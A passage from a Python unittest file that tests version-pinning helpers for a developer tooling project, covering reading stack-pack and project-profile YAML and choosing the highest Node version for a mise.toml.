                self.assertEqual(repo_tools.pin_for(pin, floor), want)

    def test_install_counts_the_programs_of_a_pack_made_for_the_project(self):
        with tempfile.TemporaryDirectory() as tmp:
            ws = Path(tmp)
            folder = ws / "stack-packs/hono"
            folder.mkdir(parents=True)
            (folder / "pack.yaml").write_text(PACK.format(id="hono", match="Hono on Bun"))
            (ws / "project-profile.yaml").write_text(yaml.safe_dump(profile()))
            found, _ = programs.wanted_from_profile(ws / "project-profile.yaml")
        self.assertIn(("node", ["22.22.3"]), [(t["id"], t["floor"]) for t in found])

    def test_mise_toml_gets_the_highest_version_two_apps_need(self):
        tools = [{"id": "node", "floor": ["22.22.3"]}, {"id": "node", "floor": ["22.23.4"]}, {"id": "node", "floor": []}]
        self.assertEqual(setup_files.tool_pins(tools), {"node": "22.23.4"})


if __name__ == "__main__":
    unittest.main()
